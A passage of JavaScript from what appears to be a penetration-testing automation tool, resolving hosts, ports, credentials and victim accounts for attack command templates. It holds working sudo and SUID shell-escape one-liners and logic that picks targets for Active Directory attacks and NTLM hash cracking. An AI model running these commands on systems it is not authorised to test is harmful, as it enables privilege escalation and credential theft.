        python3: 'sudo ' + gBin + ' -c \'import os; os.system("/bin/sh")\'',
        perl: 'sudo ' + gBin + ' -e \'exec "/bin/sh";\'',
        ruby: 'sudo ' + gBin + ' -e \'exec "/bin/sh"\'',
        awk: 'sudo ' + gBin + ' \'BEGIN {system("/bin/sh")}\'',
        gawk: 'sudo ' + gBin + ' \'BEGIN {system("/bin/sh")}\'',
        mawk: 'sudo ' + gBin + ' \'BEGIN {system("/bin/sh")}\'',
        systemctl: 'sudo ' + (ctx.sudo_command || (gBin + ' status ' + (ctx.service || 'ssh.service'))),
        journalctl: 'sudo ' + (ctx.sudo_command || gBin),
        less: 'sudo ' + gBin + ' /etc/hosts',
        more: 'sudo ' + gBin + ' /etc/hosts',
        man: 'sudo ' + (ctx.sudo_command || (gBin + ' man'))
      };
      if (gSudoMap[gKey]) {
        ctx.gtfobins_sudo = gSudoMap[gKey];
      } else if (root.OBOL && root.OBOL.resolve && root.OBOL.resolve.gtfoEscape) {
        var gEsc = root.OBOL.resolve.gtfoEscape(gBin, 'sudo');
        if (gEsc && gEsc.command && gEsc.command.indexOf('\n') < 0 && gEsc.command.indexOf('/path/to/') < 0) {
          ctx.gtfobins_sudo = gEsc.command;
        }
      }
      if (!ctx.gtfobins_sudo) {
        ctx.gtfobins_sudo = 'sudo ' + (ctx.sudo_command || gBin);
      }
    }
    if (!ctx.gtfobins_suid && ctx.suid_bin) {
      var sBin = String(ctx.suid_bin).trim();
      var sKey = sBin.split('/').pop().toLowerCase();
      var gSuidMap = {
        bash: sBin + ' -p',
        sh: sBin + ' -p',
        dash: sBin + ' -p',
        ash: sBin + ' -p',
        zsh: sBin,
        ksh: sBin + ' -p',
        find: sBin + ' . -exec /bin/sh -p \\; -quit',
        env: sBin + ' /bin/sh -p',
        vim: sBin + ' -c \':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")\'',
        vi: sBin + ' -c \':!sh\'',
        python: sBin + ' -c \'import os; os.execl("/bin/sh", "sh", "-p")\'',
        python2: sBin + ' -c \'import os; os.execl("/bin/sh", "sh", "-p")\'',
        python3: sBin + ' -c \'import os; os.execl("/bin/sh", "sh", "-p")\'',
        perl: sBin + ' -e \'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";\'',
        php: sBin + ' -r \'pcntl_exec("/bin/sh", ["-p"]);\'',
        ruby: sBin + ' -e \'Process::Sys.setuid(0); exec "/bin/sh"\'',
        node: sBin + ' -e \'process.setuid(0); require("child_process").spawn("/bin/sh", {stdio:[0,1,2]})\'',
        awk: sBin + ' \'BEGIN {system("/bin/sh")}\'',
        gawk: sBin + ' \'BEGIN {system("/bin/sh")}\'',
        mawk: sBin + ' \'BEGIN {system("/bin/sh")}\'',
        expect: sBin + ' -c \'spawn /bin/sh -p;interact\'',
        ionice: sBin + ' /bin/sh -p',
        nice: sBin + ' /bin/sh -p',
        stdbuf: sBin + ' -i0 /bin/sh -p',
        timeout: sBin + ' 7d /bin/sh -p',
        time: sBin + ' /bin/sh -p',
        flock: sBin + ' -u / /bin/sh -p',
        taskset: sBin + ' 1 /bin/sh -p',
        setarch: sBin + ' $(arch) /bin/sh -p',
        chroot: sBin + ' / /bin/sh -p',
        unshare: sBin + ' /bin/sh -p',
        capsh: sBin + ' --gid=0 --uid=0 --',
        gdb: sBin + ' -nx -ex \'python import os; os.execl("/bin/sh", "sh", "-p")\' -ex quit'
      };
      if (gSuidMap[sKey]) {
        ctx.gtfobins_suid = gSuidMap[sKey];
      } else if (root.OBOL && root.OBOL.resolve && root.OBOL.resolve.gtfoEscape) {
        var sEsc = root.OBOL.resolve.gtfoEscape(sBin, 'suid');
        if (sEsc && sEsc.command && sEsc.command.indexOf('\n') < 0 && sEsc.command.indexOf('/path/to/') < 0) {
          var sCmd = sEsc.command;
          if (sCmd === sKey || sCmd.indexOf(sKey + ' ') === 0) {
            sCmd = sBin + sCmd.slice(sKey.length);
          }
          ctx.gtfobins_suid = sCmd;
        }
      }
      if (!ctx.gtfobins_suid) {
        ctx.gtfobins_suid = sBin + ' -p';
      }
    }
    if (!ctx.target_computer) {
      var tcNorm = function (raw) {
        var s = String(raw || '').trim();
        var cnM = /^CN=([^,]+),/i.exec(s);
        if (cnM) s = cnM[1].trim();
        if (!s || /^the domain object$/i.test(s)) return '';
        return s.replace(/\$$/, '').split('@')[0].split('.')[0].trim();
      };
      var tcFacts = fvals('ad.delegation').concat(fvals('ad.rbcd')).concat(fvals('ad.acl_lead')).concat(fvals('ad.control_paths'));
      for (var tci = 0; tci < tcFacts.length; tci++) {
        var tcv = tcFacts[tci] || {};
        var tcArr = [tcv.target_computer, tcv.computer]
          .concat(Array.isArray(tcv.rbcd_targets) ? tcv.rbcd_targets : [])
          .concat(Array.isArray(tcv.computer_targets) ? tcv.computer_targets : [])
          .concat([tcv.target]);
        var pickedTc = '';
        for (var tcj = 0; tcj < tcArr.length; tcj++) {
          var tcClean = tcNorm(tcArr[tcj]);
          if (tcClean) { pickedTc = tcClean; break; }
        }
        if (pickedTc) { ctx.target_computer = pickedTc; break; }
      }
      if (!ctx.target_computer && ctx.dc_netbios) ctx.target_computer = String(ctx.dc_netbios).replace(/\$$/, '');
    }
    if (!ctx.victim_fqdn) {
      var vfFacts = fvals('ad.coerced_auth').concat(fvals('ad.delegation').concat(fvals('ad.rbcd')));
      for (var vfi = 0; vfi < vfFacts.length; vfi++) {
        var vfv = vfFacts[vfi] || {};
        if (vfv.victim_fqdn || vfv.target_fqdn || vfv.fqdn) { ctx.victim_fqdn = String(vfv.victim_fqdn || vfv.target_fqdn || vfv.fqdn).trim(); break; }
      }
      if (!ctx.victim_fqdn && (ctx.dc_fqdn || ctx.hostname)) ctx.victim_fqdn = ctx.dc_fqdn || ctx.hostname;
    }
    if (!ctx.socket_path) {
      var plSock = fvals('privesc.process_lead').concat(fvals('privesc.leads'));
      for (var psi = 0; psi < plSock.length; psi++) {
        var psv = plSock[psi] || {};
        if (psv.socket_path) { ctx.socket_path = String(psv.socket_path).trim(); break; }
      }
    }
    var cldFacts = fvals('cloud.credential').concat(fvals('cloud.metadata'));
    for (var cli = 0; cli < cldFacts.length; cli++) {
      var clv = cldFacts[cli] || {};
      if (!ctx.resource_group && (clv.resource_group || clv.resourceGroup)) ctx.resource_group = String(clv.resource_group || clv.resourceGroup).trim();
      if (!ctx.vm_name && (clv.vm_name || clv.vmName)) ctx.vm_name = String(clv.vm_name || clv.vmName).trim();
      if (!ctx.instance && (clv.instance || clv.instance_id || clv.instanceId)) ctx.instance = String(clv.instance || clv.instance_id || clv.instanceId).trim();
      if (!ctx.project && (clv.project || clv.project_id || clv.projectId)) ctx.project = String(clv.project || clv.project_id || clv.projectId).trim();
    }
    // Q9 discovery bridge tokens: root_script, ref_file, endpoint_path/param/method
    if (!ctx.root_script || !ctx.root_script_dir) {
      var rsFacts = fvals('privesc.root_scheduled_script');
      for (var rsi = rsFacts.length - 1; rsi >= 0; rsi--) {
        var rsv = rsFacts[rsi] || {};
        var rsPath = String(rsv.path || rsv.script || rsv.root_script || '').trim();
        if (rsPath) {
          if (!ctx.root_script) ctx.root_script = rsPath;
          if (!ctx.script_path && ctx.root_script) ctx.script_path = ctx.root_script;
          var rsDir = String(rsv.dir || '').trim() || (rsPath.indexOf('/') >= 0 ? (rsPath.slice(0, rsPath.lastIndexOf('/')) || '/') : '.');
          if (!ctx.root_script_dir) ctx.root_script_dir = rsDir;
          if (!ctx.script_dir && ctx.script_path) {
            ctx.script_dir = ctx.script_path.indexOf('/') >= 0
              ? (ctx.script_path.slice(0, ctx.script_path.lastIndexOf('/')) || '/')
              : (ctx.script_path.indexOf('\\') >= 0 ? (ctx.script_path.slice(0, ctx.script_path.lastIndexOf('\\')) || '') : rsDir);
          }
          if (!ctx.script_name && ctx.script_path) {
            ctx.script_name = String(ctx.script_path).replace(/^.*[\\/]/, '');
          }
          break;
        }
      }
    }
    if (!ctx.ref_file || !ctx.ref_file_dir) {
      var rfFacts = fvals('privesc.referenced_config_or_script');
      for (var rfi = rfFacts.length - 1; rfi >= 0; rfi--) {
        var rfv = rfFacts[rfi] || {};
        var rfPath = String(rfv.path || rfv.file || rfv.ref_file || '').trim();
        if (rfPath) {
          if (!ctx.ref_file) ctx.ref_file = rfPath;
          var rfSlash = Math.max(rfPath.lastIndexOf('/'), rfPath.lastIndexOf('\\'));
          var rfDir = String(rfv.dir || '').trim() || (rfSlash > 0 ? rfPath.slice(0, rfSlash) : (rfSlash === 0 ? '/' : '.'));
          if (!ctx.ref_file_dir) ctx.ref_file_dir = rfDir;
          break;
        }
      }
    }
    if (!ctx.endpoint_path || !ctx.endpoint_param) {
      var epFacts = fvals('web.endpoint_param');
      for (var epi = epFacts.length - 1; epi >= 0; epi--) {
        var epv = epFacts[epi] || {};
        var epPath = String(epv.path || epv.endpoint || epv.action || '').trim();
        var epParams = Array.isArray(epv.params) ? epv.params.filter(Boolean) : (epv.param ? [String(epv.param)] : []);
        if (!ctx.endpoint_path && epPath) ctx.endpoint_path = epPath.charAt(0) === '/' || /^https?:\/\//i.test(epPath) ? epPath : ('/' + epPath);
        if (!ctx.endpoint_param && epParams.length) ctx.endpoint_param = String(epParams[0]).trim();
        if (!ctx.endpoint_method && epv.method) ctx.endpoint_method = String(epv.method).toUpperCase().trim();
        if (ctx.endpoint_path && ctx.endpoint_param) break;
      }
      if (ctx.endpoint_path && !ctx.endpoint_param) ctx.endpoint_param = 'id';
      if (ctx.endpoint_path && !ctx.endpoint_method) ctx.endpoint_method = 'GET';
    }
    if (projObj) {
      if (!projMap) { projMap = Object.create(null); _baseCtxCache.set(projObj, projMap); }
      projMap[baseKey] = Object.assign({}, ctx);
    }
    }

    // Action-specific port & web_origin resolution (computed outside _baseCtxCache so per-action gates never bleed across cards)
    if (opts && opts.action) {
      var actGatesPost = [].concat(opts.action.requires_all || [], opts.action.requires_any || []);
      var gateKindsPost = actGatesPost.filter(function (gk) { return /^(?:vuln|service|web\.fingerprint)\./.test(String(gk || '')); });
      var gatePortsPost = [];
      actGatesPost.forEach(function (gk) {
        var pm = /^port:(\d+)$/.exec(String(gk || ''));
        if (pm) gatePortsPost.push(pm[1]);
      });
      var actResolvedPort = '';
      var actPortForwardedLocal = '';
      for (var gkpi = 0; gkpi < gateKindsPost.length && !actResolvedPort; gkpi++) {
        var gkpVals = scopedValues(facts, gateKindsPost[gkpi], tgt);
        if (!gkpVals.length) gkpVals = fvals(gateKindsPost[gkpi]);
        for (var gkpv = gkpVals.length - 1; gkpv >= 0; gkpv--) {
          var gpObj = gkpVals[gkpv] || {};
          var gpNum = Number(gpObj.port);
          if (!(gpNum > 0 && gpNum <= 65535) && gpObj.url) {
            var uPm = /^https?:\/\/[^\/:]+:(\d{2,5})(?:\/|$)/i.exec(String(gpObj.url));
            if (uPm) gpNum = Number(uPm[1]);
            else if (/^https:\/\//i.test(String(gpObj.url))) gpNum = 443;
            else if (/^http:\/\//i.test(String(gpObj.url))) gpNum = 80;
          }
          if (gpNum > 0 && gpNum <= 65535) {
            actResolvedPort = String(gpNum);
            if (gpObj.forwardedLocalPort) actPortForwardedLocal = String(gpObj.forwardedLocalPort);
            break;
          }
        }
      }
      if (!actResolvedPort && gatePortsPost.length) {
        for (var gppi = 0; gppi < gatePortsPost.length; gppi++) {
          var gpStr = gatePortsPost[gppi];
          if (facts && typeof facts.has === 'function' && facts.has('port:' + gpStr)) {
            actResolvedPort = gpStr;
            var pFactsForFwd = scopedValues(facts, 'port:' + gpStr, tgt);
            if (!pFactsForFwd.length) pFactsForFwd = fvals('port:' + gpStr);
            if (pFactsForFwd[0] && pFactsForFwd[0].forwardedLocalPort) actPortForwardedLocal = String(pFactsForFwd[0].forwardedLocalPort);
            break;
          }
        }
      }
      if (!actResolvedPort && gateKindsPost.length) {
        var stemAliases = { usermin: 'usermin|miniserv', webmin: 'webmin|miniserv', h2_console: 'h2', coldfusion: 'coldfusion|cfusion|jrun', solr: 'solr', gdbserver: 'gdb', mobile_mouse: 'mobile.?mouse|mobilemouse' };
        var portKindRows = [];
        var rawFactsArrForPort = (facts && Array.isArray(facts.facts)) ? facts.facts : [];
        var tgtScopeForPort = tgt ? ('host:' + tgt) : '';
        for (var pfi = 0; pfi < rawFactsArrForPort.length; pfi++) {
          var pfItem = rawFactsArrForPort[pfi];
          if (!pfItem || (pfItem.state && pfItem.state !== 'supported') || String(pfItem.kind || '').indexOf('port:') !== 0) continue;
          if (tgtScopeForPort && pfItem.scope && pfItem.scope.indexOf('host:') === 0 && pfItem.scope !== 'host:target' && pfItem.scope !== tgtScopeForPort) continue;
          var pfVal = pfItem.value && typeof pfItem.value === 'object' ? pfItem.value : {};
          portKindRows.push(Object.assign({ port: pfVal.port || Number(String(pfItem.kind).slice(5)) }, pfVal));
        }
        var openRowsForGate = scopedValues(facts, 'service.version', tgt).concat(fvals('service.version')).concat(scopedValues(facts, 'ports.open', tgt)).concat(fvals('ports.open')).concat(portKindRows);
        for (var gsi = 0; gsi < gateKindsPost.length && !actResolvedPort; gsi++) {
          var rawStem = String(gateKindsPost[gsi]).split('.').pop().toLowerCase();
          var patStr = stemAliases[rawStem] || rawStem.replace(/[^a-z0-9]+/g, '|');
          if (!patStr) continue;
          var stemRe = new RegExp('(?:^|[^a-z0-9])(?:' + patStr + ')(?:[^a-z0-9]|$)', 'i');
          for (var ori = 0; ori < openRowsForGate.length && !actResolvedPort; ori++) {
            var oVal = openRowsForGate[ori] || {};
            var oList = Array.isArray(oVal.ports) ? oVal.ports : [oVal];
            for (var oli = 0; oli < oList.length; oli++) {
              var pr = oList[oli] || {};
              var pBlob = [pr.service, pr.product, pr.version, pr.banner, pr.extra, pr.raw].filter(Boolean).join(' ');
              var pNum = Number(pr.port);
              if (pNum > 0 && pNum <= 65535 && stemRe.test(pBlob)) {
                actResolvedPort = String(pNum);
                if (pr.forwardedLocalPort) actPortForwardedLocal = String(pr.forwardedLocalPort);
                break;
              }
            }
          }
        }
      }
      var engForFwdPost = (resolved && resolved.engagement) || opts.engagement || cacheEng;
      if (actResolvedPort && !actPortForwardedLocal && engForFwdPost && engForFwdPost.ports && engForFwdPost.ports.forwards) {
        var fwMap = engForFwdPost.ports.forwards;
        var fwKeys = Object.keys(fwMap);
        for (var fki = 0; fki < fwKeys.length; fki++) {
          var fwEntry = fwMap[fwKeys[fki]];
          if (fwEntry && String(fwEntry.remotePort) === actResolvedPort && (!tgt || !fwEntry.target || fwEntry.target === tgt)) {
            actPortForwardedLocal = String(fwKeys[fki]);
            break;
          }
        }
      }
      if (actResolvedPort) {
        var effPortForKali = (opts.locus !== 'onhost' && actPortForwardedLocal) ? actPortForwardedLocal : actResolvedPort;
        if (!params.service_port && !extra.service_port) ctx.service_port = effPortForKali;
        if (!params.port && !extra.port) ctx.port = effPortForKali;
        if (opts.locus !== 'onhost' && actPortForwardedLocal && !params.target && !extra.target) {
          ctx.target = '127.0.0.1';
        }
        var uiSelOriginPost = (engForFwdPost && engForFwdPost.ui && engForFwdPost.ui.selectedWebOriginByTarget && tgt)
          ? String(engForFwdPost.ui.selectedWebOriginByTarget[tgt] || '').trim()
          : '';
        var isWebConsoleAction = !uiSelOriginPost && opts.action.id !== 'content-discovery' && opts.action.id !== 'recon-web-triage'
          && actGatesPost.some(function (gk) {
            return /^(?:vuln\.(?:h2_console|solr|coldfusion|jenkins|tomcat|jboss|axis2|glassfish|activemq|nifi|werkzeug|geoserver)|web\.fingerprint\.(?:jenkins|tomcat|jboss|axis2|glassfish|activemq|nifi|werkzeug|geoserver|h2|solr|coldfusion)|port:(?:8080|8082|8500|8983|8161|8443|9090))$/.test(String(gk || ''));
          });
        if (isWebConsoleAction && !params.web_origin && !extra.web_origin) {
          var wHost = (opts.locus !== 'onhost' && actPortForwardedLocal) ? '127.0.0.1' : (ctx.target || ctx.hostname || '127.0.0.1');
          var wPort = (opts.locus !== 'onhost' && actPortForwardedLocal) ? actPortForwardedLocal : actResolvedPort;
          var isTls = (wPort === '443' || wPort === '8443' || (facts && typeof facts.has === 'function' && facts.has('https.reachable') && !facts.has('http.reachable')));
          var wScheme = isTls ? 'https://' : 'http://';
          var wSuffix = ((wScheme === 'http://' && wPort === '80') || (wScheme === 'https://' && wPort === '443')) ? '' : (':' + wPort);
          ctx.web_origin = wScheme + wHost + wSuffix;
          if (!params.web_port && !extra.web_port) ctx.web_port = wPort;
        }
      }
    }

    // loot-materialized file tokens ({{userlist}}/{{hashfile}}/{{wordlist}}) - resolve to stable
    // paths under the workspace loot/ dir so the roast that writes {{hashfile}} and the crack that
    // reads it agree, and {{userlist}} points at the file obol can materialize from ad.user_list.
    // Only fills for an action the caller identified (opts.action); params still win over these.
    if (OBOL.loot) {
      var lt = OBOL.loot.tokensFor(opts.action || null, facts, wsd, params);
      Object.keys(lt).forEach(function (k) {
        if (ctx[k] === undefined && lt[k] !== undefined && lt[k] !== '') ctx[k] = lt[k];
      });
    }

    // extra wins
    Object.keys(extra).forEach(function (k) {
      var v = extra[k];
      if (v !== null && v !== undefined && (v !== '' || k === 'password' || k === 'nthash' || k === 'auth_realm' || k === 'authRealm')) ctx[k] = v;
    });
    if (ctx.user && !ctx.username) ctx.username = ctx.user;
    if (ctx.username && !ctx.user) ctx.user = ctx.username;
    if (ctx.nthash && String(ctx.nthash).indexOf(':') !== -1) ctx.nthash = String(ctx.nthash).split(':').pop();
    if (ctx.dahash && String(ctx.dahash).indexOf(':') !== -1) ctx.dahash = String(ctx.dahash).split(':').pop();
    if (ctx.basedn && !ctx.base_dn) ctx.base_dn = ctx.basedn;
    if (ctx.template && !ctx.cert_template) ctx.cert_template = ctx.template;
    if (ctx.group && !ctx.target_group) ctx.target_group = ctx.group;
    if (ctx.target_sam && !ctx.victim) ctx.victim = ctx.target_sam;
    if (ctx.lhost && !ctx.attacker_ip) ctx.attacker_ip = ctx.lhost;
    if (ctx.hashfile && !ctx.hashes_file) ctx.hashes_file = ctx.hashfile;
    var needsNtlmHashesSpace = !opts.action
      || (opts.action && opts.action.id === 'crack-ntlm')
      || (opts.command && String(opts.command).indexOf('ntlm_hashes_space') >= 0);
    if (needsNtlmHashesSpace && OBOL.pack && typeof OBOL.pack.collectUncrackedNtlmHashes === 'function') {
      var ntInfoCmd = OBOL.pack.collectUncrackedNtlmHashes(facts);
      if (ntInfoCmd && ntInfoCmd.hashes && ntInfoCmd.hashes.length) {
        ctx.ntlm_hashes_space = ntInfoCmd.hashes.join(' ');
      }
    }
    if (ctx.sid && !ctx.oracle_sid) ctx.oracle_sid = ctx.sid;
    if (!ctx.nmap_nse_scripts) {
      var wantNse = !opts.action || !opts.command
        || String(opts.command).indexOf('nmap_nse_scripts') >= 0
        || (opts.action.id && opts.action.id.indexOf('nmap') >= 0);
      if (wantNse) {
        var nseKey = String(ctx.nmap_ports || '');
        if (frameObjCtx && frameObjCtx._nseByPorts && Object.prototype.hasOwnProperty.call(frameObjCtx._nseByPorts, nseKey)) {
          ctx.nmap_nse_scripts = frameObjCtx._nseByPorts[nseKey];
        } else {
          var builtNse = buildNmapNseScripts(nseKey, facts);
          ctx.nmap_nse_scripts = builtNse;
          if (frameObjCtx) {
            if (!frameObjCtx._nseByPorts) frameObjCtx._nseByPorts = Object.create(null);
            frameObjCtx._nseByPorts[nseKey] = builtNse;
          }
        }
      } else {
        ctx.nmap_nse_scripts = '';
      }
    }
    var credObjForCtx = resolved && resolved.credential;
    var needCredLookup = (extra && extra.credentialId && (!credObjForCtx || credObjForCtx.id !== extra.credentialId))
      || (!credObjForCtx && ctx.user && (ctx.password || ctx.nthash));
    var allCredsForCtx = [];
    if (needCredLookup) {
      if (resolved && resolved._frame && Array.isArray(resolved._frame.registry)) {
        allCredsForCtx = resolved._frame.registry;
      } else {
        var engForCtx = (resolved && resolved.engagement) || opts.engagement || (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active());
        allCredsForCtx = (engForCtx && root.OBOL && root.OBOL.context && root.OBOL.context.credentials) ? root.OBOL.context.credentials(engForCtx) : [];
      }
    }
    if (extra && extra.credentialId && (!credObjForCtx || credObjForCtx.id !== extra.credentialId)) {
      for (var cci = 0; cci < allCredsForCtx.length; cci++) {
        if (allCredsForCtx[cci] && allCredsForCtx[cci].id === extra.credentialId) {
          credObjForCtx = allCredsForCtx[cci];
          break;
        }
      }
    }
    if (!credObjForCtx && ctx.user && (ctx.password || ctx.nthash)) {
      var uLowCtx = String(ctx.user).toLowerCase();
      var pwCtx = String(ctx.password || '');
      var ntCtx = String(ctx.nthash || '').toLowerCase();
      for (var cmi = 0; cmi < allCredsForCtx.length; cmi++) {
        var cm = allCredsForCtx[cmi];
        if (!cm || String(cm.username || cm.user || '').toLowerCase() !== uLowCtx) continue;
        if ((pwCtx && cm.password === pwCtx) || (ntCtx && String(cm.hash || cm.nthash || '').toLowerCase() === ntCtx)) {
          credObjForCtx = cm;
          break;
        }
      }
    }
    var domForLocal = String(ctx.domain || '').trim().toLowerCase();
    var realmForLocal = String(ctx.auth_realm || ctx.authRealm || (credObjForCtx && (credObjForCtx.realm || credObjForCtx.domain)) || '').trim().toLowerCase();
    var tgtIpsForDc = String(ctx.target || '').trim().split(/\s+/).filter(Boolean);
    var isTargetDcForCtx = false;
    var isNonCausalDcFact = function (f) {
      return !(f && f.value && f.value.via === 'causal-entailment');
    };
    if (facts && Array.isArray(facts.facts) && tgtIpsForDc.length) {
      isTargetDcForCtx = tgtIpsForDc.some(function (ip) {
        var sc = 'host:' + ip;
        var hostHasScan = facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.scope === sc && (f.kind === 'ports.open' || f.kind === 'scan.nmap.quick' || f.kind === 'scan.nmap.version' || f.kind === 'scan.nmap.full');
        });
        var hostOpenCount = 0;
        facts.facts.forEach(function (f) {
          if (f && f.state === 'supported' && f.scope === sc && f.kind === 'ports.open' && f.value && Array.isArray(f.value.ports)) {
            hostOpenCount = Math.max(hostOpenCount, f.value.ports.length);
          }
        });
        var hasDcProtoPort = facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.scope === sc && isNonCausalDcFact(f) && /^(?:port:(?:88|389|636|3268|3269|9389)|ad\.domain_controller|kerberos\.reachable)$/.test(f.kind || '');
        });
        if (hasDcProtoPort) return true;
        if (hostHasScan && hostOpenCount >= 3) {
          var hasSysvolOrDcHost = facts.facts.some(function (f) {
            if (!f || f.state !== 'supported' || f.scope !== sc) return false;
            if (f.kind === 'smb.shares' && f.value && Array.isArray(f.value.shares)) {
              return f.value.shares.some(function (el) { return /^(?:sysvol|netlogon)$/i.test(String((el && (el.name || el.share)) || el || '')); });
            }
            if (f.kind === 'host.hostname' && f.value) {
              return /^(?:[a-z0-9]+[-_])?dc\d*(?:[-_][a-z0-9]+)?$/i.test(String(f.value.name || f.value.hostname || '').trim());
            }
            return false;
          });
          return hasSysvolOrDcHost;
        }
        return facts.facts.some(function (f) {
          return f && f.state === 'supported' && f.scope === sc && isNonCausalDcFact(f) && f.kind === 'ad.dc_candidate';
        });
      });
    } else if (facts && typeof facts.has === 'function') {
      isTargetDcForCtx = !!(facts.has('ad.domain_controller') || facts.has('ad.dc_candidate') || facts.has('kerberos.reachable') || facts.has('port:88'));
    }
    var isAdDomForCtx = domForLocal.indexOf('.') > 0 && domForLocal !== 'workgroup';
    var hasLocalAuthValidatedOnTgt = !!(facts && Array.isArray(facts.facts) && ctx.user && tgtIpsForDc.length && facts.facts.some(function (f) {
      if (!f || f.state !== 'supported' || (f.kind !== 'credential.validated' && f.kind !== 'access.admin') || !f.value) return false;
      var scIp = /^host:/.test(f.scope || '') ? f.scope.slice(5) : (f.value.target || '');
      if (scIp && tgtIpsForDc.indexOf(scIp) < 0) return false;
      var fu = String(f.value.user || f.value.username || '').toLowerCase();
      if (fu !== String(ctx.user).toLowerCase()) return false;
      var fRealm = String(f.value.authRealm || f.value.realm || '').trim().toLowerCase();
      return f.value.accountType === 'local' || (fRealm && fRealm !== domForLocal && fRealm !== domForLocal.split('.')[0]);
    }));
    var isExplicitAdDomCred = !hasLocalAuthValidatedOnTgt && !!(credObjForCtx && credObjForCtx.domain && String(credObjForCtx.domain).indexOf('.') > 0 && String(credObjForCtx.domain).toLowerCase() !== 'workgroup' && credObjForCtx.accountType !== 'local' && !credObjForCtx.inferredDomain);
    if (isAdDomForCtx && !isTargetDcForCtx && ctx.user && !isExplicitAdDomCred) {
      var acctTypeLocal = ctx.accountType === 'local' || (credObjForCtx && credObjForCtx.accountType === 'local') || hasLocalAuthValidatedOnTgt;
      var hasExplicitLocalRealm = !!(realmForLocal && realmForLocal !== domForLocal && realmForLocal !== domForLocal.split('.')[0]);
      var hasHostHintForLocal = !!(ctx.forHost || (credObjForCtx && (credObjForCtx.forHost || credObjForCtx.realm_hint || credObjForCtx.realmHint)));
      var isSameHostAdminCred = !!(credObjForCtx && credObjForCtx.inferredDomain && credObjForCtx.originHost && tgtIpsForDc.indexOf(String(credObjForCtx.originHost)) >= 0 && /^(?:administrator|admin)$/i.test(String(ctx.user || '')));
      if (acctTypeLocal || hasExplicitLocalRealm || hasHostHintForLocal || isSameHostAdminCred) {
        ctx._localSamOnDomainHost = true;
      }
    }
    ctx._isLocalAccountType = !!(ctx.accountType === 'local' || (credObjForCtx && credObjForCtx.accountType === 'local'));
    if (opts && opts.action && opts.action.id === 'shadow-credentials') {
      var scRawList = (facts && Array.isArray(facts.facts)) ? facts.facts : [];
      var scCands = [], scGroupBad = Object.create(null);
      var scClean = function (raw) {
        var s = String(raw || '').trim();
        var cnM = /^CN=([^,]+),/i.exec(s);
        if (cnM) s = cnM[1].trim();
        s = s.split('@')[0].trim();
        return (!s || /^the domain object$/i.test(s)) ? '' : s;
      };
      var scGroupRe = /^(?:domain admins|enterprise admins|schema admins|administrators|account operators|backup operators|server operators|dnsadmins|print operators|group policy creator owners|key admins|enterprise key admins|exchange windows permissions|organization management|cert publishers|domain controllers|domain users|domain computers|remote desktop users|remote management users)$/i;
      var scAclFacts = fvals('ad.acl_lead');
      scAclFacts.forEach(function (av) {
        if (!av) return;
        (Array.isArray(av.group_targets) ? av.group_targets : []).forEach(function (gt) {
          var gtn = scClean(gt).toLowerCase();
          if (gtn) scGroupBad[gtn] = 1;
        });
      });
      var scPush = function (raw, prio) {
        var cName = scClean(raw);
        if (!cName) return;
        var cLow = cName.toLowerCase();
        if (scGroupBad[cLow] || scGroupRe.test(cLow)) return;
        if (!scCands.some(function (x) { return x.name.toLowerCase() === cLow; })) {
          scCands.push({ name: cName, prio: prio });
        }
      };
      scAclFacts.forEach(function (av) {
        if (!av) return;
        var rStr = [].concat(Array.isArray(av.rights) ? av.rights : [], av.right ? [av.right] : [], av.edge ? [av.edge] : []).join(' ');
        var keyBoost = /AddKeyCredentialLink/i.test(rStr) ? 30 : (/GenericAll|GenericWrite|WriteDACL|WriteOwner/i.test(rStr) ? 10 : 0);
        (Array.isArray(av.key_cred_targets) ? av.key_cred_targets : []).forEach(function (t) { scPush(t, 100 + keyBoost); });
        (Array.isArray(av.user_targets) ? av.user_targets : []).forEach(function (t) { scPush(t, 80 + keyBoost); });
        (Array.isArray(av.computer_targets) ? av.computer_targets : []).forEach(function (t) { scPush(t, 70 + keyBoost); });
        (Array.isArray(av.targets) ? av.targets : (av.target ? [av.target] : [])).forEach(function (t) { scPush(t, 40 + keyBoost); });
      });
      fvals('ad.attack_paths').forEach(function (pv) {
        var hops = (pv && pv.path) || [];
        for (var hi = 0; hi < hops.length; hi++) {
          var hp = hops[hi] || {};
          if (/^(?:memberof|getchanges)/i.test(String(hp.edge || ''))) continue;
          if (/group/i.test(String(hp.to_kind || ''))) continue;
          if (/user|computer/i.test(String(hp.to_kind || '')) || /AddKeyCredentialLink/i.test(String(hp.edge || ''))) {
            scPush(hp.to, /AddKeyCredentialLink/i.test(String(hp.edge || '')) ? 95 : 60);
          }
        }
      });
      if (scCands.length) {
        scCands.sort(function (a, b) { return b.prio - a.prio; });
        ctx.target_sam = scCands[0].name;
        ctx.victim = ctx.target_sam;
      } else if (ctx.target_sam && (scGroupBad[String(ctx.target_sam).toLowerCase()] || scGroupRe.test(String(ctx.target_sam)))) {
        delete ctx.target_sam;
        delete ctx.victim;
      }
    }
    if (opts && opts.action && opts.action.id === 'dpapi-secrets') {
      var dpFacts = fvals('host.dpapi_artifact').concat(fvals('config.review'));
      for (var dfi = dpFacts.length - 1; dfi >= 0; dfi--) {
        var dfv = dpFacts[dfi] || {};
        if (!ctx.user_sid && dfv.user_sid) ctx.user_sid = String(dfv.user_sid).trim();
        if (!ctx.masterkey_file && dfv.masterkey_file) ctx.masterkey_file = String(dfv.masterkey_file).trim();
        if (!ctx.credential_blob && dfv.credential_blob) ctx.credential_blob = String(dfv.credential_blob).trim();
        if (!ctx.blob && (dfv.blob || dfv.credential_blob)) ctx.blob = String(dfv.blob || dfv.credential_blob).trim();
      }
    }
    if (opts && opts.action && opts.action.id === 'windows-user-switch' && !(resolved && resolved.selectionSource === 'explicit')) {
      var swRaw = (resolved && Array.isArray(resolved.allScopedFacts)) ? resolved.allScopedFacts : ((facts && Array.isArray(facts.facts)) ? facts.facts : []);
      var swScope = tgt ? ('host:' + tgt) : '';
      var swOwned = Object.create(null), swRej = Object.create(null), swPos = Object.create(null);
      swRaw.forEach(function (sf) {
        if (!sf || !sf.value) return;
        if (swScope && sf.scope && sf.scope.indexOf('host:') === 0 && sf.scope !== 'host:target' && sf.scope !== swScope) return;
        var su = String(sf.value.user || sf.value.identity || sf.value.username || sf.value.principal || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
        if (!su) return;
